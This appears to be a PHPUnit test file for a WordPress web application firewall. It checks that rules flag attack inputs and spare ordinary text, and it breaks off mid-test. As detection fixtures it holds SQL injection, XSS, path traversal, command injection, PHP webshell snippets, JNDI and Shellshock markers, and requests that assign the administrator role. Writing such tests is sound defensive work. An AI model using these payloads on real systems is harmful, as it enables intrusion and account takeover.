<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Security\MinimalWaf;
use ShieldX\Security\WafSettings;

final class MinimalWafTest extends TestCase
{
    protected function tearDown(): void
    {
        $_POST = [];
        $_FILES = [];
    }

    public function testAdditionalRequestSignalsAndOrdinaryFields(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $request = ['uri' => '/', 'method' => 'POST', 'user_agent' => 'Mozilla'];
        foreach (['cmd=_notify-validate', 'cmd=_xclick', 'cmd=_cart', 'message=$(document).ready(fn)', 'message=$("#header").hide()', 'note=How to unserialize this value', 'note={{unsubscribe_url}}'] as $value) {
            self::assertSame('log', $waf->evaluate($request + ['body' => $value])['action'], $value);
        }
        foreach ([
            'SX-WAF-CRS-002' => '{"name":"\u00252e\u00252e\u00252fwp-config.php"}',
            'SX-WAF-CRS-003' => '<a href="jav&#x09;ascript:demo()">',
            'SX-WAF-CRS-004' => 'cmd=_cart;id',
            'SX-WAF-CRS-005' => 'url=http://2130706433/',
            'SX-WAF-CRS-011' => "filename*=UTF-8''file%2epht",
            'SX-WAF-CRS-017' => str_repeat('field_identifier_name=x&', 7) . 'data=' . base64_encode('<?' . 'php echo 1;'),
        ] as $id => $body) {
            self::assertContains($id, $waf->evaluate($request + ['body' => $body])['rules'], $body);
        }
        $part = "--a\r\nContent-Disposition: form-data; name=\"field\"\r\n\r\n" . 'UNION SELECT 1' . "\r\n--a--";
        self::assertContains('SX-WAF-CRS-001', $waf->evaluate($request + ['body' => $part, 'content_type' => 'multipart/form-data; boundary=a'])['rules']);
        self::assertContains('SX-WAF-CRS-013', $waf->evaluate($request + ['headers' => ['x-forwarded-host' => 'foreign.example']])['rules']);
        self::assertContains('SX-WAF-CRS-020', $waf->evaluate($request + ['query_string' => 'next=//other-domain.example/path'])['rules']);
        self::assertSame('block', $waf->evaluate($request + ['body_sources' => ['upload_code']], true)['action']);
    }

    public function testWordPressUploadsAndOrdinaryRedirectFieldsRemainUsable(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([true, false] as $early) {
            foreach (['action=upload-plugin', 'action=upload-theme', 'action=upload-attachment', 'name=Jacob&redirect_to=/wp-admin/index.php'] as $query) {
                $request = ['uri' => '/wp-admin/update.php?' . $query, 'query_string' => $query, 'method' => 'POST', 'user_agent' => 'Mozilla'];
                self::assertSame('log', $waf->evaluate($request, $early)['action'], $query);
                self::assertContains('SX-WAF-CRS-011', $waf->evaluate($request + ['body' => 'filename="test&file.pht"'], $early)['rules']);
            }
            self::assertContains('SX-WAF-CRS-012', $waf->evaluate(['query_string' => 'action=upload'], $early)['rules']);
        }
    }

    public function testShortTagInPictureBytesIsNoCode(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'uploadCode');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }
        // Bytes such as these occur in about one of a hundred pictures of 1 MB.
        foreach (["\x91<?\$a\x02\xF3\x88=", "<? \$Q(\x00\x10", "<?\x07\$_", '<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>'] as $picture) {
            self::assertFalse($method->invoke(null, "\xFF\xD8\xFF\xE0" . $picture . "\xFF\xD9"), bin2hex($picture));
        }
        foreach (['<' . '?php system(1);', '<' . '?=`id`; $a=$b;', '<' . '?$a=$_GET[1];$a();', '<' . "? \$f = \$_POST['f'];"] as $code) {
            self::assertTrue($method->invoke(null, "\xFF\xD8\xFF\xE0" . $code), $code);
        }
    }

    public function testVisitorPagesOfOtherSitesInHeadersAreNoRedirect(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $own = (string) parse_url(home_url('/'), PHP_URL_HOST);
        foreach ([
            ['headers' => ['cookie' => 'a=1; return_to=https://other.example/checkout', 'referer' => 'https://search.example/?next=https://other.example/']],
            ['headers' => ['x-forwarded-host' => $own]],
            ['headers' => ['x-forwarded-host' => $own . ', www.' . $own]],
            ['query_string' => 'redirect_to=//www.' . $own . '/cart'],
        ] as $request) {
            self::assertSame([], $waf->evaluate($request + ['uri' => '/', 'method' => 'GET', 'user_agent' => 'Mozilla'])['rules'], (string) json_encode($request));
        }
        foreach (['other.example', $own . ', other.example', 'other.example, ' . $own] as $host) {
            self::assertContains('SX-WAF-CRS-013', $waf->evaluate(['uri' => '/', 'method' => 'GET', 'headers' => ['x-forwarded-host' => $host]])['rules'], $host);
        }
    }

    public function testOnlyAPageOfTheSameAddressCountsAsSamePage(): void
    {
        $method = new \ReflectionMethod(\ShieldX\Core\Plugin::class, 'sentFromSamePage');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }
        $host = ['host' => 'admin.example:8443'];
        foreach ([
            [true, ['sec-fetch-site' => 'same-origin', 'origin' => 'https://other-name.example']],
            [true, ['origin' => 'https://admin.example:8443']],
            [true, ['referer' => 'https://admin.example:8443/wp-admin/']],
            [false, []],
            [false, ['origin' => 'null']],
            [false, ['sec-fetch-site' => 'cross-site', 'origin' => 'https://admin.example:8443']],
            [false, ['sec-fetch-site' => 'none']],
            [false, ['origin' => 'https://admin.example']],
            [false, ['origin' => 'https://evil.example', 'referer' => 'https://admin.example:8443/']],
            [false, ['referer' => 'https://admin.example:8443@evil.example/']],
        ] as [$expected, $headers]) {
            self::assertSame($expected, $method->invoke(null, ['headers' => $headers + $host]), (string) json_encode($headers));
        }
    }

    public function testKnownSenderIsCheckedByVirtualPatchesOnly(): void
    {
        $patch = ['id' => 'SX-VP-TEST', 'category' => 'virtual_patch', 'virtual_patch' => true, 'fields' => ['body'], 'patterns' => ['~weak_field=1~'], 'score' => 100, 'action' => 'block'];
        $waf = new MinimalWaf(array_merge(MinimalWaf::defaultRules(), [$patch]), new WafSettings(['mode' => 'enforce']));
        $request = ['uri' => '/wp-admin/admin-ajax.php', 'method' => 'POST', 'body' => 'code=<script>track()</script>' . str_repeat('x', 700000)];
        self::assertSame('block', $waf->evaluate($request)['action']);
        foreach ([true, false] as $early) {
            self::assertSame([], $waf->evaluate($request + ['patches_only' => true], $early)['rules']);
            self::assertSame(['SX-VP-TEST'], $waf->evaluate(['body' => 'weak_field=1&code=<script>'] + $request + ['patches_only' => true], $early)['rules']);
        }
    }

    public function testMultipartCodeSampleIsNotAnUploadedFile(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'multipartInspectionText');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }
        $type = 'multipart/form-data; boundary=test';
        foreach (['' => false, '; filename="sample.txt"' => true] as $filename => $expected) {
            $body = "--test\r\nContent-Disposition: form-data; name=\"sample\"$filename\r\n\r\n<?php echo 1;\r\n--test--";
            $code = false;
            $text = $method->invokeArgs(null, [$body, $type, 8192, &$code]);
            self::assertStringContainsString('<?php echo 1;', $text);
            self::assertSame($expected, $code);
        }
    }

    public function testUploadInspectionIsBoundedAndSpansChunks(): void
    {
        $stream = fopen('php://memory', 'w+b');
        fwrite($stream, str_repeat('X', 65534) . '<?' . 'php echo 1;');
        rewind($stream);
        $method = new \ReflectionMethod(MinimalWaf::class, 'uploadStreamContainsCode');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }
        $budget = 65536;
        self::assertFalse($method->invokeArgs(null, [$stream, &$budget]));
        self::assertSame(0, $budget);
        rewind($stream);
        $budget = 131072;
        self::assertTrue($method->invokeArgs(null, [$stream, &$budget]));
        fclose($stream);
    }

    public function testRequestTextSanitizerRemovesUnicodeLineSeparators(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'sanitizeRequestText');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        self::assertSame('first second', $method->invoke(null, "first\u{2028}second"));
        self::assertSame('first second', $method->invoke(null, "first\u{2029}second"));
    }

    public function testRawUriAndHeaderSurfacesAreInspectedBeforeDisplaySanitization(): void
    {
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/?q=<script>alert(1)</script>',
                'QUERY_STRING' => 'q=<script>alert(1)</script>',
                'REQUEST_METHOD' => 'GET',
                'REMOTE_ADDR' => '203.0.113.20',
                'HTTP_USER_AGENT' => 'Mozilla',
                'HTTP_X_TEST' => "safe\r\nX-Injected: yes",
            ];

            $request = MinimalWaf::requestFromGlobals(new WafSettings(), false);
            $result = (new MinimalWaf(null, new WafSettings(['mode' => 'enforce'])))->evaluate($request);
        } finally {
            $_SERVER = $server;
        }

        self::assertStringContainsString('<script>', $request['query_string']);
        self::assertSame('/', $request['path']);
        self::assertStringContainsString("\r\n", $request['headers']['x-test']);
        self::assertTrue($result['matched']);
        self::assertSame('block', $result['action']);
        self::assertContains('SX-WAF-CRS-003', $result['rules']);
        self::assertContains('SX-WAF-CRS-006', $result['rules']);
    }

    public function testPathSignaturesAndQueryAttribution(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            'UNION SELECT' => 'SX-WAF-CRS-001',
            'javascript:' => 'SX-WAF-CRS-003',
            'onclick=' => 'SX-WAF-CRS-003A',
        ] as $text => $id) {
            $segment = rawurlencode($text);
            foreach (['path' => '/example/' . $segment, 'query_string' => '/example/?term=' . $segment] as $field => $uri) {
                $result = $waf->evaluate(['uri' => $uri, 'query_string' => (string) parse_url($uri, PHP_URL_QUERY)]);
                $matches = array_values(array_filter($result['rule_details'], static function (array $detail) use ($id): bool {
                    return $detail['id'] === $id;
                }));
                self::assertSame([$field], array_column($matches, 'field'), $id);
            }
        }
        $result = $waf->evaluate(['uri' => '/category/union-square/', 'user_agent' => 'Mozilla/5.0']);
        self::assertSame([], $result['rules']);
    }

    public function testBase64BodyIncludesSqlCommentNormalizedRepresentation(): void
    {
        $surfaces = MinimalWaf::inspectionSurfaces(['body' => base64_encode('sample/* separator */terms')]);
        self::assertStringContainsString('sample terms', $surfaces['body']);
    }

    public function testOrdinaryTextDoesNotTriggerBroadSignatures(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            ['query_string' => 'online=true'],
            ['body' => "Select a chapter\n---\nContinue reading"],
            ['body' => 'Example template literal: ${product.name}'],
            ['query_string' => 's=C99'],
        ] as $fields) {
            $result = $waf->evaluate($fields + ['method' => 'POST', 'uri' => '/example/', 'user_agent' => 'Mozilla/5.0']);
            self::assertSame([], $result['rules']);
        }
    }

    public function testNarrowedSignaturesStillRecognizeRelevantContextWithoutAClientIp(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            'select/*' => 'SX-WAF-CRS-001',
            'onbeforetoggle=' => 'SX-WAF-CRS-003A',
            '${7*7}' => 'SX-WAF-CRS-008',
            '/c99.php' => 'SX-WAF-CRS-012',
            's=r57' => 'SX-WAF-CRS-012',
        ] as $text => $rule) {
            $result = $waf->evaluate(['method' => 'POST', 'uri' => '/example/', 'body' => $text, 'user_agent' => 'Mozilla/5.0']);
            self::assertContains($rule, $result['rules'], $text);
        }
    }

    public function testBudgetExhaustionBlocksInEnforcingModesAndLogsInMonitorMode(): void
    {
        $rules = [
            [
                'id' => 'SX-WAF-TEST-BUDGET',
                'name' => 'Budget probe',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => array_fill(0, 513, '~\\Anever-match\\z~'),
                'score' => 0,
                'action' => 'log',
            ],
        ];

        foreach (['enforce', 'temporary', 'monitor'] as $mode) {
            $result = (new MinimalWaf($rules, new WafSettings(['mode' => $mode])))->evaluate([
                'uri' => '/',
                'query_string' => 'safe=value',
                'method' => 'GET',
            ]);

            self::assertTrue($result['matched'], $mode);
            self::assertTrue($result['budget_exhausted'], $mode);
            self::assertSame('pattern_limit', $result['budget_exhausted_reason'], $mode);
            $expectedAction = in_array($mode, ['enforce', 'temporary'], true) ? 'block' : 'log';
            self::assertSame($expectedAction, $result['action'], $mode);
            self::assertTrue($result['would_block'], $mode);
            self::assertContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['rules'], $mode);
            if (in_array($mode, ['enforce', 'temporary'], true)) {
                self::assertContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['blocking_rules'], $mode);
                self::assertNotContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['challenge_rules'], $mode);
            } else {
                self::assertNotContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['blocking_rules'], $mode);
                self::assertNotContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['challenge_rules'], $mode);
            }
        }
    }

    public function testBudgetExhaustionDoesNotOverrideAGenuineBlockingRule(): void
    {
        $rules = [
            [
                'id' => 'SX-WAF-TEST-ATTACK',
                'name' => 'Attack probe',
                'category' => 'test',
                'severity' => 'high',
                'fields' => ['query_string'],
                'patterns' => ['~dangerous_payload~'],
                'score' => 100,
                'action' => 'block',
            ],
            [
                'id' => 'SX-WAF-TEST-BUDGET',
                'name' => 'Budget probe',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => array_fill(0, 513, '~\Anever-match\z~'),
                'score' => 0,
                'action' => 'log',
            ],
        ];

        $result = (new MinimalWaf($rules, new WafSettings(['mode' => 'enforce'])))->evaluate([
            'uri' => '/',
            'query_string' => 'dangerous_payload',
            'method' => 'GET',
        ]);

        self::assertTrue($result['budget_exhausted']);
        self::assertSame('pattern_limit', $result['budget_exhausted_reason']);
        self::assertSame('block', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SX-WAF-TEST-ATTACK', $result['blocking_rules']);
        self::assertContains('SHIELDX-WAF-EVALUATION-BUDGET', $result['blocking_rules']);
    }

    public function testEvaluationBudgetReportsTheSpecificExhaustionReason(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'evaluationBudgetReason');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        self::assertSame('pattern_limit', $method->invoke(null, 200.0, 512, 100.0));
        self::assertSame('time_limit', $method->invoke(null, 100.0, 0, 100.0));
        self::assertSame('', $method->invoke(null, 200.0, 0, 100.0));
    }

    public function testSchedulingDelayCannotRelaxCpuPatternOrElapsedLimits(): void
    {
        $budget = new \ReflectionMethod(MinimalWaf::class, 'evaluationBudgetReason');
        $cpu = new \ReflectionMethod(MinimalWaf::class, 'processCpuSeconds');
        if (PHP_VERSION_ID < 80100) {
            $budget->setAccessible(true);
            $cpu->setAccessible(true);
        }

        // The original deadline is 35 ms after the start. Simulate 60 ms elapsed.
        $deadline = 10.035;
        self::assertSame('time_limit', $budget->invoke(null, $deadline, 77, 10.060, null));
        $start = $cpu->invoke(null);
        if ($start === null) {
            return;
        }

        self::assertSame('', $budget->invoke(null, $deadline, 77, 10.060, $start));
        self::assertSame('pattern_limit', $budget->invoke(null, $deadline, 512, 10.060, $start));
        self::assertSame('time_limit', $budget->invoke(null, $deadline, 139, 10.060, $start - 0.036));
        self::assertSame('time_limit', $budget->invoke(null, $deadline, 139, 10.060, $start + 1.0));
        self::assertSame('time_limit', $budget->invoke(null, $deadline, 139, 10.126, $start));
    }

    public function testPcreFailuresChallengeInEnforceModeInsteadOfFailingOpen(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-PCRE',
                'name' => 'Broken test rule',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~[~'],
                'score' => 0,
                'action' => 'log',
            ],
        ], new WafSettings(['mode' => 'enforce']));

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => 'safe=value',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('challenge', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SHIELDX-WAF-PCRE-ERROR', $result['rules']);
        self::assertContains('SHIELDX-WAF-PCRE-ERROR', $result['challenge_rules']);
        self::assertNotEmpty($result['pcre_errors']);
        self::assertSame('SX-WAF-TEST-PCRE', $result['pcre_errors'][0]['rule']);
        self::assertSame('query_string', $result['pcre_errors'][0]['field']);
        self::assertNotSame('', $result['pcre_errors'][0]['message']);
    }

    public function testPcreFailuresRemainLogOnlyOutsideEnforcingModes(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-PCRE',
                'name' => 'Broken test rule',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~[~'],
                'score' => 0,
                'action' => 'log',
            ],
        ], new WafSettings(['mode' => 'log_only']));

        $result = $waf->evaluate([
            'uri' => '/',
            'query_string' => 'safe=value',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertSame('log', $result['action']);
        self::assertTrue($result['would_block']);
        self::assertContains('SHIELDX-WAF-PCRE-ERROR', $result['rules']);
        self::assertNotContains('SHIELDX-WAF-PCRE-ERROR', $result['challenge_rules']);
        self::assertNotEmpty($result['pcre_errors']);
    }

    public function testSensitiveParsedFormValuesAreInspectedWithoutReturningTheirContents(): void
    {
        $previousServer = $_SERVER;
        $_SERVER = [
            'REQUEST_METHOD' => 'POST',
            'REQUEST_URI' => '/wp-admin/admin-ajax.php',
            'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
            'HTTP_USER_AGENT' => 'Mozilla',
        ];
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf([[
            'id' => 'fixture-form-value',
            'fields' => ['body'],
            'patterns' => ['~fixture-form-marker~'],
        ]], $settings);

        try {
            foreach (['email', 'token', 'first_name', 'pwd'] as $field) {
                $_POST = ['action' => 'fixture_save', $field => 'fixture-form-marker'];
                $result = $waf->evaluate(MinimalWaf::requestFromGlobals($settings));

                self::assertSame('block', $result['action'], $field);
                self::assertSame(['fixture-form-value'], $result['rules']);
                self::assertStringNotContainsString('fixture-form-marker', (string) json_encode($result));
            }

            $_POST = ['profile' => ['token' => str_repeat(' ', $settings->maxBodyInspectionBytes() + 1)]];
            $request = MinimalWaf::requestFromGlobals($settings);
            self::assertSame($settings->maxBodyInspectionBytes(), strlen($request['body']));
            self::assertTrue($request['body_truncated']);
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $waf->evaluate($request)['blocking_rules']);
        } finally {
            $_SERVER = $previousServer;
        }
    }

    public function testUrlEncodedBodyRehydrationOnlyFillsAnEmptyPostSurface(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'rehydratePostedFields');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        // phpcs:disable WordPress.Security.NonceVerification.Missing -- This regression test exercises the post-body restoration guard directly.
        $originalPost = $_POST;
        try {
            $_POST = [];
            $method->invoke(null, [
                'action' => 'checkout',
                'coupon_code' => 'summer',
            ], 'POST');
            self::assertSame([
                'action' => 'checkout',
                'coupon_code' => 'summer',
            ], $_POST);

            $_POST = ['action' => 'already-parsed'];
            $method->invoke(null, ['action' => 'replacement'], 'POST');
            self::assertSame(['action' => 'already-parsed'], $_POST);

            $_POST = [];
            $method->invoke(null, ['action' => 'put'], 'PUT');
            self::assertSame([], $_POST);
        } finally {
            $_POST = $originalPost;
        }
        // phpcs:enable WordPress.Security.NonceVerification.Missing
    }

    public function testBenignRequestDoesNotMatch(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/about/',
            'query_string' => 'page=1',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertFalse($result['matched']);
        self::assertSame('log_only', $result['mode']);
        self::assertSame(MinimalWaf::ENGINE_VERSION, $result['engine_version']);
        self::assertArrayHasKey('pattern_evaluations', $result);
        self::assertArrayHasKey('budget_exhausted', $result);
        self::assertArrayHasKey('budget_exhausted_reason', $result);
        self::assertArrayHasKey('body_truncated', $result);
        self::assertArrayHasKey('score_threshold_action', $result);
        self::assertArrayHasKey('inspected_surfaces', $result);
        self::assertFalse($result['budget_exhausted']);
        self::assertSame('', $result['budget_exhausted_reason']);
        self::assertFalse($result['body_truncated']);
        self::assertSame('none', $result['score_threshold_action']);
    }

    public function testOrdinarySearchesAndCommentDoNotTriggerBlockingRules(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));

        foreach (['how to select from the drop down menu', '1+1=2 or 1=1'] as $search) {
            $query = 's=' . rawurlencode($search);
            $result = $waf->evaluate([
                'uri' => '/?' . $query,
                'query_string' => $query,
                'user_agent' => 'Mozilla',
                'method' => 'GET',
            ]);
            self::assertSame('log', $result['action'], $search);
            self::assertFalse($result['would_block']);
        }

        $result = $waf->evaluate([
            'uri' => '/wp-comments-post.php',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => http_build_query(['comment' => 'You can use SELECT * FROM table WHERE id = 1 in MySQL, or the <script> tag in HTML.']),
        ]);
        self::assertSame('log', $result['action']);
        self::assertFalse($result['would_block']);
    }

    public function testSqlInjectionRequestMatches(): void
    {
        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-json/wp/v2/posts',
            'query_string' => 'id=1%20UNION%20SELECT%20password%20FROM%20wp_users',
            'user_agent' => 'Mozilla',
            'method' => 'GET',
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-001', $result['rules']);
        self::assertSame('log', $result['action']);
        self::assertTrue($result['would_block']);
    }

    public function testEditorInspectionRequiresVerifiedCookieCapabilityOriginAndNonce(): void
    {
        $server = $_SERVER;
        $post = $_POST;
        $auth = [
            'shieldx_test_current_user_id' => 42,
            'shieldx_test_cookie_user' => 42,
            'shieldx_test_current_user_can' => ['unfiltered_html' => true],
            'shieldx_test_valid_nonces' => ['wp_rest' => 'rest-token'],
        ];
        $previous = array_intersect_key($GLOBALS, $auth);
        try {
            foreach ($auth as $key => $value) {
                $GLOBALS[$key] = $value;
            }
            $_SERVER = [
                'REQUEST_URI' => '/wp-admin/admin-ajax.php',
                'REQUEST_METHOD' => 'POST',
                'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
                'HTTP_ORIGIN' => 'https://example.test',
                'HTTP_X_WP_NONCE' => 'rest-token',
                'HTTP_USER_AGENT' => 'Mozilla',
            ];
            $_POST = ['example' => '<script>ordinary_editor_example</script>'];
            $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
            $evaluate = static function () use ($waf): string {
                return $waf->evaluate(MinimalWaf::requestFromGlobals())['action'];
            };
            self::assertSame('log', $evaluate());
            $_POST['example'] = str_repeat('ordinary paragraph ', 2500);
            $large = MinimalWaf::requestFromGlobals();
            $result = $waf->evaluate($large);
            self::assertTrue($result['body_truncated']);
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $result['rules']);
            self::assertSame('log', $result['action']);
            self::assertFalse($result['would_block']);
            self::assertSame([], $result['blocking_rules']);
            self::assertSame(0, $result['score']);
            unset($_SERVER['HTTP_X_WP_NONCE']);
            self::assertSame('block', $evaluate());
            $_SERVER['HTTP_X_WP_NONCE'] = 'rest-token';
            $GLOBALS['shieldx_test_current_user_can'] = ['read' => true];
            self::assertSame('block', $evaluate());
            $GLOBALS['shieldx_test_current_user_can'] = ['unfiltered_html' => true];
            $_POST['example'] = '<script>ordinary_editor_example</script>';
            $_SERVER['HTTP_ORIGIN'] .= ':8443';
            self::assertSame('block', $evaluate());
            $_SERVER['HTTP_ORIGIN'] = 'https://example.test';
            unset($_SERVER['HTTP_X_WP_NONCE']);
            self::assertSame('block', $evaluate());
            $_SERVER['HTTP_X_WP_NONCE'] = 'rest-token';
            $GLOBALS['shieldx_test_cookie_user'] = 1;
            self::assertSame('block', $evaluate());
            $GLOBALS['shieldx_test_cookie_user'] = 42;
            $GLOBALS['shieldx_test_current_user_can'] = ['read' => true];
            self::assertSame('block', $evaluate());
        } finally {
            $_SERVER = $server;
            $_POST = $post;
            foreach ($auth as $key => $value) {
                unset($GLOBALS[$key]);
            }
            foreach ($previous as $key => $value) {
                $GLOBALS[$key] = $value;
            }
        }
    }

    public function testNewManagedSignalsMatchInertFixturesOnTheirIntendedSurfaces(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $cases = [
            'PHP source marker' => ['SX-WAF-CRS-017', ['body' => 'example=' . rawurlencode('<?php')]],
            'Serialized empty object' => ['SX-WAF-CRS-018', ['headers' => ['Cookie' => 'example=O:8:"stdClass":0:{}']]],
            'Incomplete lookup marker' => ['SX-WAF-CRS-019', ['headers' => ['X-Example' => '$' . '{jndi:}']]],
            'Empty shell declaration' => ['SX-WAF-CRS-019', ['headers' => ['X-Example' => '() {} ;']]],
            'Repository path' => ['SX-WAF-WP-002', ['uri' => '/.git/HEAD']],
            'Upload metadata' => ['SX-WAF-CRS-011', [
                'content_type' => 'multipart/form-data',
                'files' => ['upload' => ['name' => '.htaccess', 'type' => 'text/plain', 'size' => 10]],
            ]],
            'Unsupported fetch scheme' => ['SX-WAF-CRS-005', ['body' => 'url=gopher://example.test/']],
            'Include field' => ['SX-WAF-CRS-010', ['body' => '{"include":"https://example.test/example"}']],
            'Include alias' => ['SX-WAF-CRS-010', ['query_string' => 'inc=https://example.test/example.txt']],
            'SQL ordering syntax' => ['SX-WAF-CRS-001', ['query_string' => 'orderby=' . rawurlencode('(CASE WHEN')]],
            'Command callback name' => ['SX-WAF-CRS-004', ['query_string' => 'fn=system']],
            'Scheme-relative redirect probe' => ['SX-WAF-CRS-020', ['query_string' => 'redirect_to=%2F%2Fevil.test%2F']],
            'Versioned SQL comment' => ['SX-WAF-CRS-001', ['body' => 'phrase=/*!50000UNION*/ SELECT']],
        ];
        foreach ($cases as $label => [$rule, $request]) {
            $result = $waf->evaluate($request + [
                'uri' => '/example',
                'user_agent' => 'Mozilla',
                'method' => 'POST',
            ]);
            self::assertSame([], $result['pcre_errors'], $label);
            self::assertContains($rule, $result['blocking_rules'], $label);
            self::assertSame('block', $result['action'], $label);
        }
    }

    public function testAdministratorAssignmentRuleIsScopedToAjaxWrites(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $request = [
            'uri' => '/wp-admin/admin-ajax.php',
            'method' => 'POST',
            'user_agent' => 'Mozilla',
            'body' => 'role=administrator',
        ];
        foreach (['role=administrator', 'default_role=administrator', 'wp_capabilities%5Badministrator%5D=1'] as $body) {
            self::assertContains('SX-WAF-WP-007', $waf->evaluate(array_replace($request, ['body' => $body]))['blocking_rules']);
        }
        self::assertNotContains('SX-WAF-WP-007', $waf->evaluate(array_replace($request, ['uri' => '/contact']))['rules']);
        self::assertNotContains('SX-WAF-WP-007', $waf->evaluate(array_replace($request, ['method' => 'GET']))['rules']);
        self::assertNotContains('SX-WAF-WP-007', $waf->evaluate(array_replace($request, ['body' => 'role=subscriber']))['rules']);
    }

    public function testCoreOptionRuleLeavesOrdinaryAjaxFieldsAlone(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $request = [
            'uri' => '/wp-admin/admin-ajax.php',
            'method' => 'POST',
            'user_agent' => 'Mozilla',
            'body' => 'option_name=users_can_register',
        ];
        self::assertContains('SX-WAF-WP-008', $waf->evaluate($request)['blocking_rules']);
        self::assertContains('SX-WAF-WP-008', $waf->evaluate(array_replace($request, ['body' => 'users_can_register=1']))['blocking_rules']);
        self::assertNotContains('SX-WAF-WP-008', $waf->evaluate(array_replace($request, ['uri' => '/contact']))['rules']);
        self::assertNotContains('SX-WAF-WP-008', $waf->evaluate(array_replace($request, ['method' => 'GET']))['rules']);
        self::assertNotContains('SX-WAF-WP-008', $waf->evaluate(array_replace($request, ['body' => 'option_name=widget_title']))['rules']);
    }

    public function testParsedLoginBodyInjectionIsInspected(): void
    {
        $method = new \ReflectionMethod(MinimalWaf::class, 'bodyFromInput');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }

        $_POST = [
            'log' => 'admin UNION SELECT user_pass FROM wp_users',
            'pwd' => 'normal-password',
        ];

        $body = $method->invoke(null, [
            'REQUEST_METHOD' => 'POST',
            'REQUEST_URI' => '/wp-login.php',
            'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
        ], new WafSettings());

        $result = (new MinimalWaf())->evaluate([
            'uri' => '/wp-login.php',
            'query_string' => '',
            'user_agent' => 'Mozilla',
            'method' => 'POST',
            'content_type' => 'application/x-www-form-urlencoded',
            'body' => (string) $body['body'],
            'body_truncated' => (bool) $body['truncated'],
        ]);

        self::assertTrue($result['matched']);
        self::assertContains('SX-WAF-CRS-001', $result['rules']);
        self::assertStringNotContainsString('normal-password', (string) json_encode($result));
    }

    public function testRuleSetWithoutBodySurfaceCanSkipRequestBodyHydration(): void
    {
        $waf = new MinimalWaf([
            [
                'id' => 'SX-WAF-TEST-QUERY',
                'name' => 'Query only',
                'category' => 'test',
                'severity' => 'low',
                'fields' => ['query_string'],
                'patterns' => ['~alpha~'],
                'score' => 1,
                'action' => 'log',
            ],
        ]);
        $server = $_SERVER;

        try {
            $_SERVER = [
                'REQUEST_URI' => '/wp-login.php',
                'QUERY_STRING' => 'q=alpha',
                'HTTP_USER_AGENT' => 'Mozilla',
                'REQUEST_METHOD' => 'POST',
                'REMOTE_ADDR' => '203.0.113.10',
                'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
            ];
            $_POST = [
                'log' => 'admin UNION SELECT user_pass FROM wp_users',
                'pwd' => 'normal-password',
            ];

            $request = MinimalWaf::requestFromGlobals(new WafSettings(), $waf->needsRequestBody());
            $result = $waf->evaluate($request);
        } finally {
            $_SERVER = $server;
            $_POST = [];
        }

        self::assertFalse($waf->needsRequestBody());
        self::assertSame('', $request['body']);
        self::assertSame([], $request['body_sources']);
        self::assertTrue($result['matched']);
        self::assertContains('query_string', $result['inspected_surfaces']);
        self::assertNotContains('body', $result['inspected_surfaces']);
